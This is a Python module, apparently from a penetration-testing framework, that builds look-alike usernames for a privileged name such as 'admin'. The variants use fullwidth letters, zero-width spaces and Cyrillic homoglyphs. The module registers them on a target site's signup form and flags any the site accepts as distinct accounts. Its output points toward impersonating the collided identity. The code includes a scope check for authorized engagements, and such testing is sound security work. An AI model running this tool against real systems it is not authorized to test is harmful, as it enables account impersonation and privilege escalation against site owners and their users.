"""Unicode-normalization auth attacks.

A username that NFKC-normalizes to an existing privileged name (e.g. fullwidth
"ADMIN", or dotless-i "admın") can slip past a uniqueness check that compares
raw bytes while a later lookup normalizes — letting you register a second
"admin" or impersonate one. Also covers zero-width / homoglyph confusables.

`collisions(target)` builds candidate usernames that normalize to `target`.
`UnicodeAuthTester` registers them and flags the ones a target accepts as
distinct accounts (the normalization mismatch).
"""
from __future__ import annotations

import unicodedata
from urllib.parse import urlencode

from engines.evidence import HTTPRequest
from core.scope import assert_in_scope

# fullwidth map + common homoglyph/confusable substitutions
_FULLWIDTH = {c: chr(ord(c) - 0x61 + 0xFF41) for c in "abcdefghijklmnopqrstuvwxyz"}
_CONFUSABLE = {"i": "ı", "a": "а", "e": "е", "o": "о", "c": "с"}  # some Cyrillic look-alikes


def _fullwidth(s: str) -> str:
    return "".join(_FULLWIDTH.get(c, c) for c in s)


def collisions(target: str = "admin") -> list[str]:
    """Candidate usernames that NFKC-normalize to `target` or are confusable."""
    out = set()
    fw = _fullwidth(target)
    if unicodedata.normalize("NFKC", fw) == target:
        out.add(fw)
    # zero-width space inside (display collides, bytes differ)
    out.add(target[: len(target) // 2] + "​" + target[len(target) // 2:])
    # trailing zero-width
    out.add(target + "​")
    # dotless-i style homoglyphs (do not necessarily NFKC-collide; still confusable)
    out.add("".join(_CONFUSABLE.get(c, c) for c in target))
    out.discard(target)
    return sorted(out)


def normalizes_to(candidate: str, target: str) -> bool:
    return unicodedata.normalize("NFKC", candidate) == target


class UnicodeAuthTester:
    def __init__(self, engagement, inner_transport, register_path: str,
                 username_field="username", password_field="password"):
        self.engagement = engagement
        self.inner = inner_transport
        self.register_path = register_path
        self.uf = username_field
        self.pf = password_field

    def _register(self, base_url: str, username: str, password="Passw0rd!123"):
        from urllib.parse import urljoin
        url = urljoin(base_url if base_url.endswith("/") else base_url + "/",
                      self.register_path)
        assert_in_scope(self.engagement, url)
        body = urlencode({self.uf: username, self.pf: password})
        req = HTTPRequest("POST", url,
                          {"Content-Type": "application/x-www-form-urlencoded"}, body)
        return self.inner.send(req)

    def test(self, base_url: str, target_user: str = "admin") -> list[dict]:
        """Register each collision; flag ones accepted as a distinct account
        while normalizing to the privileged target (the mismatch)."""
        issues = []
        for cand in collisions(target_user):
            resp = self._register(base_url, cand)
            created = 200 <= resp.status_code < 300
            nfkc = normalizes_to(cand, target_user)
            if created and (nfkc or "​" in cand):
                issues.append({
                    "technique": "unicode-normalization",
                    "username": cand.encode("unicode_escape").decode(),
                    "normalizes_to_target": nfkc,
                    "detail": f"Accepted a username that collides with '{target_user}' "
                              f"({'NFKC-equal' if nfkc else 'display-equal'}) — "
                              f"uniqueness/normalization mismatch; test for privilege "
                              f"or data access as the collided identity.",
                })
        return issues
